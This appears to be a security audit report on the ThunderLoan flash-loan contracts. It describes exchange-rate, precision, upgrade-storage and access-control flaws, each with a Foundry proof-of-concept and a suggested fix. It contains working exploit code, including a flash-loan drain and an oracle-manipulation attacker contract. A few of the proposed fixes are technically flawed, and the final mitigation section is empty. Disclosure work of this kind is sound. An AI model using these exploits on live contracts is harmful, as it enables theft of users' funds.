# Root + Impact (Constant update of exchange rate during funds deposit leads to catastrophic scenarios)

- **Root**: The `ThunderLoan::deposit` function also updates the exchange rate whenever any liquidity provider deposits his funds. Whereas the exchange rate should only be updated whenever a user takes a flash loan.
- **Impact**: This will lead to some extra profits to the early depositors as the exchange rate will go up like crazy, thus letting them earn the profits of later depositors as well.

## Description

- **Normal Behaviour**:
    - The whole system of Thunder Loan works around the liquidity providers and the user who take flash loans. Liquidity Providers deposit the assets and earns interest accordingly. On the other hand, users take flash loans and pays some fees.
    - The point is, every time a user takes flash loan, the fees those users pay is actually provided to the liquidity providers itself by updating the exchange rate according to those fees.
- **Issue**:
    - Here's the plot twist, the `deposit` function also calculates fees and updates the exchange rate whenever any liquidity provider deposits his funds.
    - This means, even if no user has yet taken a flash loan, the exchange rate keeps increasing which will mint less asset tokens to the further liquidity providers. And it will be a huge loss to the late comers because in a `redeem` situation, the early liquidity providers will eat all their portions due to high increased exchange rate.

```solidity
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
        AssetToken assetToken = s_tokenToAssetToken[token];
        uint256 exchangeRate = assetToken.getExchangeRate();
        uint256 mintAmount = (amount * assetToken.EXCHANGE_RATE_PRECISION()) / exchangeRate; // `mintAmount` depends on exchangeRate
        emit Deposit(msg.sender, token, amount);
        assetToken.mint(msg.sender, mintAmount);
    @>  uint256 calculatedFee = getCalculatedFee(token, amount);
    @>  assetToken.updateExchangeRate(calculatedFee); // Increases with the fees
        token.safeTransferFrom(msg.sender, address(assetToken), amount);
    }

    ...

    function redeem(
        IERC20 token,
        uint256 amountOfAssetToken
    )
        external
        revertIfZero(amountOfAssetToken)
        revertIfNotAllowedToken(token)
    {
        // ...
        
        // tokens to be redeemed depend on exchange rate as well
    @>  uint256 amountUnderlying = (amountOfAssetToken * exchangeRate) / assetToken.EXCHANGE_RATE_PRECISION();

        // ...
    }
```

## Risk

- **Likelihood: High**
    - The exchange rate gets updated every time a liquidity provider deposits some funds

- **Impact: High**
    - Mints very less asset tokens as liquidity providers start coming in due to that chain reaction
    - A lot of users will loose their funds in this whole process
    - Much of the benefit is taken by the early depositors
    - Puts the whole system in risk, financially.

## Proof of Concept

1. Here's how the exploit scenario unfolds:
    - Initially, the exchange rate will be `1e18`, which was set by the contract itself.
    - As LP1 deposits some funds of tokenA, an equal amount of `AssetToken` gets minted to the LP1, but the exchange rate increases.
    - Now, when LP2 deposits same amount of funds as of LP1, he will receive less `AssetToken` as compared to LP1 due to that increased exchange rate. Even now, the exchange rate increases furthermore.
    - No flash loan happens (let's say). And LP1 decides to redeem his underlying token i.e. tokenA. Due to the increased exchange rate, he will get a lot more underlying tokens by burning his `AssetToken`.
    - Whereas, LP2 will get error when he tries to redeem using all his `AssetToken`. This is because, LP1 eats up some funds of LP2 as well due to the weird increase of exchange rate.

2. Add the following test into `test/unit/ThunderLoanTest.t.sol`:

    ```solidity
    function test__depositUpdatesExchangeRate() public setAllowedToken hasDeposits {
        // First liquidity provider already deposited tokenA
        // Let's see what's the exchange rate
        console.log("ExchangeRate after LP1 deposits: ", thunderLoan.getAssetFromToken(tokenA).getExchangeRate());

        // The initial exchange rate was 1e18, but it has now increased...

        // Let's visualize another liquidity provider deposits tokenA
        address liquidityProvider2 = address(789);

        vm.startPrank(liquidityProvider2);
        tokenA.mint(liquidityProvider2, DEPOSIT_AMOUNT);
        tokenA.approve(address(thunderLoan), DEPOSIT_AMOUNT);
        thunderLoan.deposit(tokenA, DEPOSIT_AMOUNT);
        vm.stopPrank();

        // Now the exchange rate has increased
        console.log("ExchangeRate after LP2 deposits: ", thunderLoan.getAssetFromToken(tokenA).getExchangeRate());

        // Let's see what both liquidity providers get if they chose to redeem the underlying token
        // Also, make sure that no flash loan has taken place yet
        vm.prank(liquidityProvider);
        thunderLoan.redeem(tokenA, type(uint256).max); // means redeem everything

        vm.prank(liquidityProvider2);
        vm.expectRevert(); // fails because `liquidityProvider1` gained some portion of `liquidityProvider2` due to the increased exchange rate
        thunderLoan.redeem(tokenA, type(uint256).max);

        console.log("Balance of LiquidityProvider 1: ", tokenA.balanceOf(liquidityProvider));
        console.log("Balance of LiquidityProvider 2: ", tokenA.balanceOf(liquidityProvider2));

    }
    ```

3. Run it using:

    ```bash
    forge test --mt test__depositUpdatesExchangeRate -vv
    ```

4. Logs:

    ```log
    Ran 1 test for test/unit/ThunderLoanTest.t.sol:ThunderLoanTest
    [PASS] test__depositUpdatesExchangeRate() (gas: 1691146)
    Logs:
    ExchangeRate after LP1 deposits:  1003000000000000000
    ExchangeRate after LP2 deposits:  1004506753369945082
    Balance of LiquidityProvider 1:  1004506753369945082000
    Balance of LiquidityProvider 2:  0
    
    Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 9.58ms (2.99ms CPU time)
    ```

## Recommended Mitigation

Simply remove the fee calculation and any update of exchange rate within the `deposit` function.

```diff
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
        AssetToken assetToken = s_tokenToAssetToken[token];
        uint256 exchangeRate = assetToken.getExchangeRate();
        uint256 mintAmount = (amount * assetToken.EXCHANGE_RATE_PRECISION()) / exchangeRate;
        emit Deposit(msg.sender, token, amount);
        assetToken.mint(msg.sender, mintAmount);
-       uint256 calculatedFee = getCalculatedFee(token, amount);
-       assetToken.updateExchangeRate(calculatedFee);
        token.safeTransferFrom(msg.sender, address(assetToken), amount);
    }
```

<!-- # Root + Impact (Wrongly implemented modifier in the ThunderLoanUpgraded restricts the initialize function completely)

- **Root**: The upgraded `ThunderLoanUpgraded` contract is using `initializer` modifier in its `ThunderLoanUpgraded::initialize` function.
- **Impact**: This leads to `ThunderLoanUpgraded` not able to call `initialize` at all, as it is been initialized again with the same version.

## Description

- We know that this protocol is thinking about upgrading the implementation contract at some point, and that's why `ThunderLoanUpgraded` was under scope. Also, it uses `UUPS` and `Initializable` for those upgrades and initializing the stuff.
- It's advised to initialize as early as possible, and the `initialize` function are meant to have `initializer` modifier which restricts any further initialization and sets the version number to 1 as well. That means, every time a the logic is updated (i.e. updating the implementation contract), we will get a new version.
- But, in the `ThunderLoanUpgraded` contract — which happens to be the next implementation — we are using that `initializer` modifier again in the `initialize` function. And this will lead to the same version number i.e. 1 and thus, reverting it right away.
- The protocol completely missed the basic that new implementations are meant to use `reinitializer` with some version number.

```solidity
    // ThunderLoanUpgraded.sol, line 140

@>  function initialize(address tswapAddress) external initializer {
        // ...
    }
```

## Risk

- **Likelihood**: High
    - This system is expecting the upgrade to `ThunderLoanUpgraded`
    - Usually, the `initialize` function is always called after making the upgrade
- **Impact**: Medium
    - Not able to call `initialize` function at all
    - The new upgrade will be halted
    - Various hidden issues probably

## Proof Of Concept

1. Add the following test to `test/unit/ThunderLoanTest.t.sol`

    ```solidity
    function test__ReinitializationFailsInThunderLoanUpgraded() public {
        // Let's upgrade the implementation contract
        ThunderLoanUpgraded thunderLoanUpgraded = new ThunderLoanUpgraded();
        UUPSUpgradeable(thunderLoan).upgradeToAndCall(address(thunderLoanUpgraded), "");

        // Let's try to reinitialize the contract
        thunderLoanUpgraded = ThunderLoanUpgraded(address(proxy));
        vm.expectRevert();
        thunderLoanUpgraded.initialize(address(mockPoolFactory));
    }
    ```

2. Run the test using:

    ```bash
    forge test --mt test__ReinitializationFailsInThunderLoanUpgraded
    ```

## Recommended Mitigation

The `initializer` modifier should be replaced by `reinitializer(2)`, if the version number is 2.

```diff
-   function initialize(address tswapAddress) external initializer {
+   function initialize(address tswapAddress) external reinitializer(2) {
        //...
    }
``` -->

# Root + Impact (Dust being collected due to loss of precision in redeem function)

- **Root**: There's a loss of precision in the `ThunderLoan::redeem` function during the calculation of `amountUnderlying`, as it's not been rounded up.
- **Impact**: With this, dust will start getting collected in the protocol itself. The amount might looks tiny, but after a while it will get a lot bigger.

## Description

- **Normal Behaviour**: The protocol is intended to take funds from Liquidity Providers, collect fees from users who process flash loans, and then redeem the funds to liquidity providers along with the interest they accrued which is coming from those fees obviously. Overall, no dust or pending amount should be left in the protocol.
- **Issue**: Unfortunately, the case discussed above doesn't appear to be completely true. As there's definitely a case of loss of precision in the system when we calculate the `amountUnderlying` in the `redeem` function. Due to this, the Liquidity providers will start losing some wei every time. The worse part? This amount will keep getting bigger and bigger overtime. And no one's there to collect it anyway.

```solidity
function redeem(
    IERC20 token,
    uint256 amountOfAssetToken
)
    external
    revertIfZero(amountOfAssetToken)
    revertIfNotAllowedToken(token)
{
    // ...

@>  uint256 amountUnderlying = (amountOfAssetToken * exchangeRate) / assetToken.EXCHANGE_RATE_PRECISION();

    // ...
}
```

## Risk

- **Likelihood**: High
    - Occurs every time a liquidity provider tries to redeem his underlying tokens

- **Impact**: Medium
    - Dust getting collected in the protocol leading to a good amount of loss collectively.
    - Frequent users will get affected more than others.

## Proof of Concept

1. First, add this particular modifier in `test/unit/ThunderLoanTest.t.sol`

    ```solidity
    modifier flashLoan() {
        uint256 amountToBorrow = AMOUNT * 100;
        uint256 calculatedFee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);
        vm.startPrank(user);
        tokenA.mint(address(mockFlashLoanReceiver), AMOUNT);
        thunderLoan.flashloan(address(mockFlashLoanReceiver), tokenA, amountToBorrow, "");
        vm.stopPrank();
        _;
    }
    ```

2. Next, add this test

    ```solidity
    function test__DustBeingCollectedInProtocolDueToLossPrecisionInRedeem() public setAllowedToken hasDeposits flashLoan {
        // Current exchange rate
        console.log("ExchangeRate after user processed a flash loan: ", thunderLoan.getAssetFromToken(tokenA).getExchangeRate());

        // A new liquidity provider comes into play
        address liquidityProvider2 = address(789);

        // Mints himself some tokens
        vm.prank(liquidityProvider2);
        tokenA.mint(liquidityProvider2, DEPOSIT_AMOUNT);

        uint256 initialBalance = tokenA.balanceOf(liquidityProvider2);
        console.log("Balance of liquidity provider 2 before deposit: ", initialBalance);

        // Deposits
        vm.startPrank(liquidityProvider2);
        tokenA.approve(address(thunderLoan), DEPOSIT_AMOUNT);
        thunderLoan.deposit(tokenA, DEPOSIT_AMOUNT);
        vm.stopPrank();

        console.log("Balance of liquidity provider 2 after deposit: ", tokenA.balanceOf(liquidityProvider2));
        // LP2 will get less asset tokens due to increased exchange rate
        console.log("AssetToken balance of liquidity provider 2 after deposit: ", thunderLoan.getAssetFromToken(tokenA).balanceOf(liquidityProvider2));

        // Redeem
        vm.prank(liquidityProvider2);
        thunderLoan.redeem(tokenA, type(uint256).max);

        console.log("Balance of liquidity provider 2 after redeem: ", tokenA.balanceOf(liquidityProvider2));
        assertNotEq(tokenA.balanceOf(liquidityProvider2), initialBalance);
    }
    ```

3. Run the test using:

    ```bash
    forge test --mt test__DustBeingCollectedInProtocolDueToLossPrecisionInRedeem -vv
    ```

4. Logs:

    ```log
    Ran 1 test for test/unit/ThunderLoanTest.t.sol:ThunderLoanTest
    [PASS] test__DustBeingCollectedInProtocolDueToLossPrecisionInRedeem() (gas: 1803371)
    Logs:
    ExchangeRate after user processed a flash loan:  1003000000000000000
    Balance of liquidity provider 2 before deposit:  1000000000000000000000
    Balance of liquidity provider 2 after deposit:  0
    AssetToken balance of liquidity provider 2 after deposit:  997008973080757726819
    Balance of liquidity provider 2 after redeem:  999999999999999999999
    
    Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 2.33ms (878.26µs CPU time)
    ```

## Recommended Mitigation

Round up `amountUnderlying` to 1

```diff
function redeem(
        IERC20 token,
        uint256 amountOfAssetToken
    )
        external
        revertIfZero(amountOfAssetToken)
        revertIfNotAllowedToken(token)
    {
        AssetToken assetToken = s_tokenToAssetToken[token];
        uint256 exchangeRate = assetToken.getExchangeRate();
        if (amountOfAssetToken == type(uint256).max) {
            amountOfAssetToken = assetToken.balanceOf(msg.sender);
        }
-       uint256 amountUnderlying = (amountOfAssetToken * exchangeRate) / assetToken.EXCHANGE_RATE_PRECISION();
+       uint256 amountUnderlying = ((amountOfAssetToken * exchangeRate) / assetToken.EXCHANGE_RATE_PRECISION()) + 1;
        emit Redeemed(msg.sender, token, amountOfAssetToken, amountUnderlying);
        assetToken.burn(msg.sender, amountOfAssetToken);
        assetToken.transferUnderlyingTo(msg.sender, amountUnderlying);
    }
```

# Root + Impact (Unprotected deposits can lead to full drainage during flash loans)

- **Root**: The `ThunderLoan::deposit` function isn't protected by anything whenever a user processes some kind of flashloans. It leaves an open window for the user to deposit the same funds (taken through flashloan) into the contract, and then redeem it later.
- **Impact**: This leads to the drainage of the whole contract. Simple and Straight.

## Description

- **Normal Behaviour**: The working of flash loans should be simple: User takes the flash loan, do some stuff, and returns it in the same transaction. The system also checks whether the user returned the funds or not, and if not then the transaction reverts.
- **Issue**:
    - Everything seems good, but the protocol didn't protect the `deposit` function during the flash loan calls.
    - As we can see that the flashloan does a naive check of balances before and after the flash loan. But ain't of much use.
    - This will provide opportunity to malicious users where they can deposit that same flash loan, and redeem it later. Thus, hitting two birds with a stone.

    ```solidity
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
    @>  // No protection against flash loans, anyone can call this function
    }

    ...

    function flashloan(
        address receiverAddress,
        IERC20 token,
        uint256 amount,
        bytes calldata params
    )
        external
        revertIfZero(amount)
        revertIfNotAllowedToken(token)
    {
        // ...

        // Flash loan stuff happens

        // ...

        uint256 endingBalance = token.balanceOf(address(assetToken));
    @>  if (endingBalance < startingBalance + fee) {
            revert ThunderLoan__NotPaidBack(startingBalance + fee, endingBalance);
        }
    }
    ```

## Risk

- **Likelihood: High**
    - No rocket science, easy to do such malicious behaviour
    - The longer the user waits, the bigger the profit

- **Impact: High**
    - Instant drain of the whole contract
    - What was implemented as feature, turned out to be its grave!!

## Proof of Concept

1. In order to make this PoC work, we gotta make some changes in the existing `ThunderLoan::deposit`, `test/mock/MockFlashLoanReceiver`, and `src/interfaces/IThunderLoan.sol`

    - Removing the malicious exchange rate updates in the `deposit` function of `ThunderLoan` contract (as they mess up with the calculations)

        ```diff
        function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
            AssetToken assetToken = s_tokenToAssetToken[token];
            uint256 exchangeRate = assetToken.getExchangeRate();
            uint256 mintAmount = (amount * assetToken.EXCHANGE_RATE_PRECISION()) / exchangeRate;
            emit Deposit(msg.sender, token, amount);
            assetToken.mint(msg.sender, mintAmount);
        -   uint256 calculatedFee = getCalculatedFee(token, amount);
        -   assetToken.updateExchangeRate(calculatedFee);
            token.safeTransferFrom(msg.sender, address(assetToken), amount);
        }
        ```

    - Adding `deposit` and `redeem` in IThunderLoan interface

        ```diff
        interface IThunderLoan {
            function repay(address token, uint256 amount) external;
        +   function deposit(address token, uint256 amount) external;
        +   function redeem(address token, uint256 amount) external;
        }
        ```
    
    - Turning `MockFlashLoanReceiver` to the malicious one

        ```diff
        @@ -41,11 +41,20 @@ contract MockFlashLoanReceiver {
                    revert MockFlashLoanReceiver__onlyThunderLoan();
                }
                IERC20(token).approve(s_thunderLoan, amount + fee);
        -        IThunderLoan(s_thunderLoan).repay(token, amount + fee);
        +        IThunderLoan(s_thunderLoan).deposit(token, amount + fee);
                s_balanceAfterFlashLoan = IERC20(token).balanceOf(address(this));
                return true;
            }
        
        +    function callRedeem(address token, uint256 amount) external {
        +        if (msg.sender != s_owner) {
        +            revert MockFlashLoanReceiver__onlyOwner();
        +        }
        +
        +        IThunderLoan(s_thunderLoan).redeem(token, amount);
        +    }
        +
        ```

2. As we are all set, now add the following test in `test/unit/ThunderLoanTest.t.sol`

    ```solidity
    function test__MaliciousFlashLoanerDrainsTheWholeContract() public setAllowedToken hasDeposits {
        // Current underlying token balance inside the AssetToken linked to TokenA
        uint256 initialBalance = tokenA.balanceOf(address(thunderLoan.getAssetFromToken(tokenA)));
        console.log("Initial balance: ", initialBalance);

        // A malicious user calls for the flashLoan
        // uint256 amountToBorrow = AMOUNT * 100;
        tokenA.mint(address(mockFlashLoanReceiver), AMOUNT);

        vm.prank(user);
        thunderLoan.flashloan(address(mockFlashLoanReceiver), tokenA, initialBalance, "");

        // Well, the user didn't return the flashloan, instead deposited it. Now if he calls redeem
        vm.prank(user);
        mockFlashLoanReceiver.callRedeem(address(tokenA), type(uint256).max);

        uint256 finalBalance = tokenA.balanceOf(address(thunderLoan.getAssetFromToken(tokenA)));
        console.log("Final balance:   ", finalBalance);
        assertEq(finalBalance, 0);
    }
    ```

3. Run the test using:

    ```bash
    forge test --mt test__MaliciousFlashLoanerDrainsTheWholeContract -vv
    ```

4. Logs:

    ```log
    Ran 1 test for test/unit/ThunderLoanTest.t.sol:ThunderLoanTest
    [PASS] test__MaliciousFlashLoanerDrainsTheWholeContract() (gas: 1723985)
    Logs:
    Initial balance:  1000000000000000000000
    Final balance:    0
    
    Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 6.38ms (2.04ms CPU time)
    ```

## Recommended Mitigation

The `deposit` function should be protected against any call while the flash loan is being processed. To do this, we can add a newly created modifier to it.

```diff
+   modifier isFlashLoaning(IERC20 token) {
+       if (s_currentlyFlashLoaning[token]) {
+           revert("Cannot call deposit");
+       }
+   }

-   function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
+   function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token)  isFlashLoaning(token) {
        // ...
    }
```
   
# Root + Impact (Any Malicious User can initialize the contract's state by frontrunning the owner's transaction)

- **Root**: There's no access control on the `ThunderLoan::initialize` function, and we know `initialize` is a critical function.
- **Impact**: The actual owner will hardly have any control if someone else called that `initialize` function than him.

## Description

- **Normal Behaviour**: In the UUPS pattern, as the implementation contract is deployed, its `initialize` function has to be called as early as possible to avoid any annoying scenarios. And that function is obviously called by the owner itself, not by someone else.
- **Issue**:
    - The `initialize` function lacks any type of access control. This means, after the contract is deployed, there will be a race condition to call that `initialize` function. And whoever calls it, might be having a certain amount of control on this contract itself.
    - Even if the actual owner tries to call the `initialize` function immediately after deploying the contract or through some script. Any malicious user or miner can easily front run his transaction by either paying high fees or some other means.

```solidity
@>  function initialize(address tswapAddress) external initializer { // Lacks access control!!
        __Ownable_init(msg.sender);
        __UUPSUpgradeable_init();
        __Oracle_init(tswapAddress);
        s_feePrecision = 1e18;
        s_flashLoanFee = 3e15; // 0.3% ETH fee
    }
```

## Risk

- **Likelihood: Medium**
    - The attacker definitely needs to force his transaction ahead of the owner. So this will need some funds, constant monitoring of the chain, and right timing.

- **Impact: High**
    - Many of the owner related important functions can turn under attacker's control.
    - The control be useless now and has to be flagged by the protocol to be not used. But how many, and for how long?
    - Damages the trust and reputation of the protocol

## Proof of Concept

1. In this PoC, we will just demonstrate how anyone can call this `initialize` function, assuming that a front running is being taken place.

2. Include this test in the `test/unit/BaseTest.t.sol`

    ```solidity
    function test__MaliciousUserInitializedTheContract() public {
        // Let's create a new thunderLoan contract
        ThunderLoan naiveThunderLoan = new ThunderLoan();

        // It will need a new proxy as well
        ERC1967Proxy naiveProxy = new ERC1967Proxy(address(naiveThunderLoan), "");
        naiveThunderLoan = ThunderLoan(address(naiveProxy));

        // Malicious user
        address maliciousUser = address(123);
        
        // Here, the malicious user front runs the initialize function call
        vm.prank(maliciousUser);
        naiveThunderLoan.initialize(address(mockPoolFactory));

        // Actual owner's transaction is reverted
        vm.expectRevert();
        naiveThunderLoan.initialize(address(mockPoolFactory));
    }
    ```

3. Run it using:

    ```bash
    forge test --mt test__MaliciousUserInitializedTheContract
    ```

## Recommended Mitigation

1. Either the contract should create a pre-discussed admin address in the contract itself, and thus it will be re-checked whether that admin is the caller of `initialize` function

    ```diff
    +   address constant ADMIN = address("our_admin_address");
        
        ...

    function initialize(address tswapAddress) external initializer {
    +   if (msg.sender != ADMIN) {
    +       revert();
    +   }

        // ...
    }
    ```

2. Or, use some kind of access control like `onlyOwner` which just lets the deployer of the contract call this `initialize` function.

# Mixing up variable location causes storage collisions in `ThunderLoan::s_flashLoanFee` and `ThunderLoan::s_currentlyFlashLoaning`

## Description

`ThunderLoan.sol` has two variables in the following order:

    ```solidity
    uint256 private s_feePrecision;
    uint256 private s_flashLoanFee; // 0.3% ETH fee
    ```

However, the expected upgraded contract ThunderLoanUpgraded.sol has them in a different order.

    ```solidity
    uint256 private s_flashLoanFee; // 0.3% ETH fee
    uint256 public constant FEE_PRECISION = 1e18;
    ```

Due to how Solidity storage works, after the upgrade, the `s_flashLoanFee` will have the value of `s_feePrecision`. You cannot adjust the positions of storage variables when working with upgradeable contracts.

## Risk

- **Likelihood: High**: The protocol is already expecting this contract to upgrade, means it will definitely be the issue

- **Impact: High**: After upgrade, the `s_flashLoanFee` will have the value of `s_feePrecision`. This means that users who take out flash loans right after an upgrade will be charged the wrong fee. Additionally the `s_currentlyFlashLoaning` mapping will start on the wrong storage slot.

## Proof Of Code

1. Add the following test to `ThunderLoanTest.t.sol`

    ```solidity
    // You'll need to import `ThunderLoanUpgraded` as well
    import { ThunderLoanUpgraded } from "../../src/upgradedProtocol/ThunderLoanUpgraded.sol";

    function testUpgradeBreaks() public {
        uint256 feeBeforeUpgrade = thunderLoan.getFee();
        vm.startPrank(thunderLoan.owner());
        ThunderLoanUpgraded upgraded = new ThunderLoanUpgraded();
        thunderLoan.upgradeTo(address(upgraded));
        uint256 feeAfterUpgrade = thunderLoan.getFee();

        assert(feeBeforeUpgrade != feeAfterUpgrade);
    }
    ```

2. Run it using:

    ```bash
    forge test --mt testUpgradeBreaks -vv
    ```

3. Logs:

    ```log
    Ran 1 test for test/unit/ThunderLoanTest.t.sol:ThunderLoanTest
    [PASS] testUpgradeBreaks() (gas: 4650974)
    Logs:
    Fee before upgrade:  3000000000000000
    Fee after upgrade:  1000000000000000000
    
    Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 7.29ms (2.02ms CPU time)
    ```

## Recommended Mitigation

Do not switch the positions of the storage variables on upgrade, and leave a blank if you're going to replace a storage variable with a constant. In `ThunderLoanUpgraded.sol`:

```diff
-    uint256 private s_flashLoanFee; // 0.3% ETH fee
-    uint256 public constant FEE_PRECISION = 1e18;
+    uint256 private s_blank;
+    uint256 private s_flashLoanFee; 
+    uint256 public constant FEE_PRECISION = 1e18;
```

# fee are less for non standard ERC20 Token

## Description

Within the functions `ThunderLoan::getCalculatedFee()` and `ThunderLoanUpgraded::getCalculatedFee()`, an issue arises with the calculated fee value when dealing with non-standard ERC20 tokens. Specifically, the calculated value for non-standard tokens appears significantly lower compared to that of standard ERC20 tokens.

```solidity
function getCalculatedFee(IERC20 token, uint256 amount) public view returns (uint256 fee) {
    //slither-disable-next-line divide-before-multiply
@>  uint256 valueOfBorrowedToken = (amount * getPriceInWeth(address(token))) / s_feePrecision;
    //slither-disable-next-line divide-before-multiply
@>  fee = (valueOfBorrowedToken * s_flashLoanFee) / s_feePrecision;
}
```

## Risk

- **Likelihood: High/Medium**
    - Occurs whenever any non-standard token is used

- **Impact: High**
    - Users pay less fees as compared to those who are using standardized tokens

## Proof Of Concept

Let's say:

- user_1 asks a flashloan for 1 ETH.
- user_2 asks a flashloan for 2000 USDT.

then

```solidity
function getCalculatedFee(IERC20 token, uint256 amount) public view returns (uint256 fee) {
    
    //1 ETH = 1e18 WEI
    //2000 USDT = 2 * 1e9 WEI

    uint256 valueOfBorrowedToken = (amount * getPriceInWeth(address(token))) / s_feePrecision;

    // valueOfBorrowedToken ETH = 1e18 * 1e18 / 1e18 WEI
    // valueOfBorrowedToken USDT= 2 * 1e9 * 1e18 / 1e18 WEI

    fee = (valueOfBorrowedToken * s_flashLoanFee) / s_feePrecision;

    //fee ETH = 1e18 * 3e15 / 1e18 = 3e15 WEI = 0,003 ETH
    //fee USDT: 2 * 1e9 * 3e15 / 1e18 = 6e6 WEI = 0,000000000006 ETH
}
```

The fee for the user_2 are much lower then user_1 despite they asks a flashloan for the same value (hypothesis 1 ETH = 2000 USDT).

## Recommended Mitigation

Adjust the precision accordingly with the allowed tokens considering that the non standard ERC20 haven't 18 decimals.

# Using TSwap as price oracle leads to price and oracle manipulation attacks

## Description

The TSwap protocol is a constant product formula based AMM (automated market maker). The price of a token is determined by how many reserves are on either side of the pool. Because of this, it is easy for malicious users to manipulate the price of a token by buying or selling a large amount of the token in the same transaction, essentially ignoring protocol fees.

    ```solidity
    // line 192
    uint256 fee = getCalculatedFee(token, amount);
    ...

    function getCalculatedFee(IERC20 token, uint256 amount) public view returns (uint256 fee) {
        //slither-disable-next-line divide-before-multiply
        uint256 valueOfBorrowedToken = (amount * getPriceInWeth(address(token))) / s_feePrecision;
        //slither-disable-next-line divide-before-multiply
        fee = (valueOfBorrowedToken * s_flashLoanFee) / s_feePrecision;
    }
    ```

`getCalculatedFee()` uses the function `OracleUpgradeable::getPriceInWeth` to calculate the price of a single underlying token in WETH:

    ```solidity
    function getPriceInWeth(address token) public view returns (uint256) {
        address swapPoolOfToken = IPoolFactory(s_poolFactory).getPool(token);
        return ITSwapPool(swapPoolOfToken).getPriceOfOnePoolTokenInWeth();
    }
    ```

## Risk

- **Likelihood: High**
    - Very easy to perform such an attack
    - TSwap is already a rigged protocol anyway, and using its pool reserves as price matching makes the whole thing worse.

- **Impact: Medium**
    - Liquidity providers will drastically reduced fees for providing liquidity.
    - Even this tiny bit of impact is enough to drive users away from this protocol.

## Proof Of Concept

1. The following all happens in 1 transaction:

    - User takes a flash loan from `ThunderLoan` for 1000 `tokenA`. They are charged the original fee `fee1`. During the flash loan, they do the following:
        - User sells 1000 `tokenA`, tanking the price.
        - Instead of repaying right away, the user takes out another flash loan for another 1000 `tokenA`
            - Due to the fact that the way `ThunderLoan` calculates price based on the `TSwapPool` this second flash loan is substantially cheaper.
    - The user then repays the first flash loan, and then repays the second flash loan.

2. Here's the PoC showing this using a malicious flash loan receiver called `AttackFlashLoanReceiver`. First add this contract:

    ```solidity
    // SPDX-License-Identifier: MIT
    pragma solidity 0.8.20;

    import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
    import { SafeERC20 } from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
    import { IFlashLoanReceiver, IThunderLoan } from "../../src/interfaces/IFlashLoanReceiver.sol";
    import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
    import { MockTSwapPool } from "./MockTSwapPool.sol";
    import { ThunderLoan } from "../../src/protocol/ThunderLoan.sol";

    contract AttackFlashLoanReceiver {
        error AttackFlashLoanReceiver__onlyOwner();
        error AttackFlashLoanReceiver__onlyThunderLoan();

        using SafeERC20 for IERC20;

        address s_owner;
        address s_thunderLoan;

        uint256 s_balanceDuringFlashLoan;
        uint256 s_balanceAfterFlashLoan;

        uint256 public attackAmount = 1e20;
        uint256 public attackFee1;
        uint256 public attackFee2;
        address tSwapPool;
        IERC20 tokenA;

        constructor(address thunderLoan, address _tSwapPool, IERC20 _tokenA) {
            s_owner = msg.sender;
            s_thunderLoan = thunderLoan;
            s_balanceDuringFlashLoan = 0;
            tSwapPool = _tSwapPool;
            tokenA = _tokenA;
        }

        function executeOperation(
            address token,
            uint256 amount,
            uint256 fee,
            address initiator,
            bytes calldata params
        )
            external
            returns (bool)
        {
            s_balanceDuringFlashLoan = IERC20(token).balanceOf(address(this));

            // check if it is the first time through the reentrancy
            bool isFirst = abi.decode(params, (bool));

            if (isFirst) {
                // Manipulate the price
                MockTSwapPool(tSwapPool).setPrice(1e15);
                // repay the initial, small loan
                IERC20(token).approve(s_thunderLoan, attackFee1 + 1e6);
                IThunderLoan(s_thunderLoan).repay(address(tokenA), 1e6 + attackFee1);
                ThunderLoan(s_thunderLoan).flashloan(address(this), tokenA, attackAmount, abi.encode(false));
                attackFee1 = fee;
                return true;
            } else {
                attackFee2 = fee;
                // simulate withdrawing the funds from the price pool
            //MockTSwapPool(tSwapPool).setPrice(1e18);
                // repay the second, large low fee loan
                IERC20(token).approve(s_thunderLoan, attackAmount + attackFee2);
                IThunderLoan(s_thunderLoan).repay(address(tokenA), attackAmount + attackFee2);
                return true;
            }
        }
    }
    ```

3. Next, add the following test in `ThunderLoanTest.t.sol`:

    ```solidity
    function test_poc_smallFeeReentrancy() public setAllowedToken hasDeposits {
        uint256 price = MockTSwapPool(tokenToPool[address(tokenA)]).price();
        console.log("price before: ", price);
        // borrow a large amount to perform the price oracle manipulation
        uint256 amountToBorrow = 1e6;
        bool isFirstCall = true;
        bytes memory params = abi.encode(isFirstCall);

        uint256 expectedSecondFee = thunderLoan.getCalculatedFee(tokenA, attackFlashLoanReceiver.attackAmount());

        // Give the attacking contract reserve tokens for the price oracle manipulation & paying fees
        // For a less funded attacker, they could use the initial flash loan to perform the manipulation but pay a higher initial fee
        tokenA.mint(address(attackFlashLoanReceiver), AMOUNT);

        vm.startPrank(user);
        thunderLoan.flashloan(address(attackFlashLoanReceiver), tokenA, amountToBorrow, params);
        vm.stopPrank();
        assertGt(expectedSecondFee, attackFlashLoanReceiver.attackFee2());
        uint256 priceAfter = MockTSwapPool(tokenToPool[address(tokenA)]).price();
        console.log("price after: ", priceAfter);

        console.log("expectedSecondFee: ", expectedSecondFee);
        console.log("attackFee2: ", attackFlashLoanReceiver.attackFee2());
        console.log("attackFee1: ", attackFlashLoanReceiver.attackFee1());
    }
    ```

4. Run the test using:

    ```bash
    forge test --mt test_poc_smallFeeReentrancy -vv
    ```

5. Logs:

    ```log
    Running 1 test for test/unit/ThunderLoanTest.t.sol:ThunderLoanTest
    [PASS] test_poc_smallFeeReentrancy() (gas: 1162442)
    Logs:
    price before:  1000000000000000000
    price after:  1000000000000000
    expectedSecondFee:  300000000000000000
    attackFee2:  300000000000000
    attackFee1:  3000
    Test result: ok. 1 passed; 0 failed; 0 skipped; finished in 3.52ms
    ```

## Recommended Mitigation

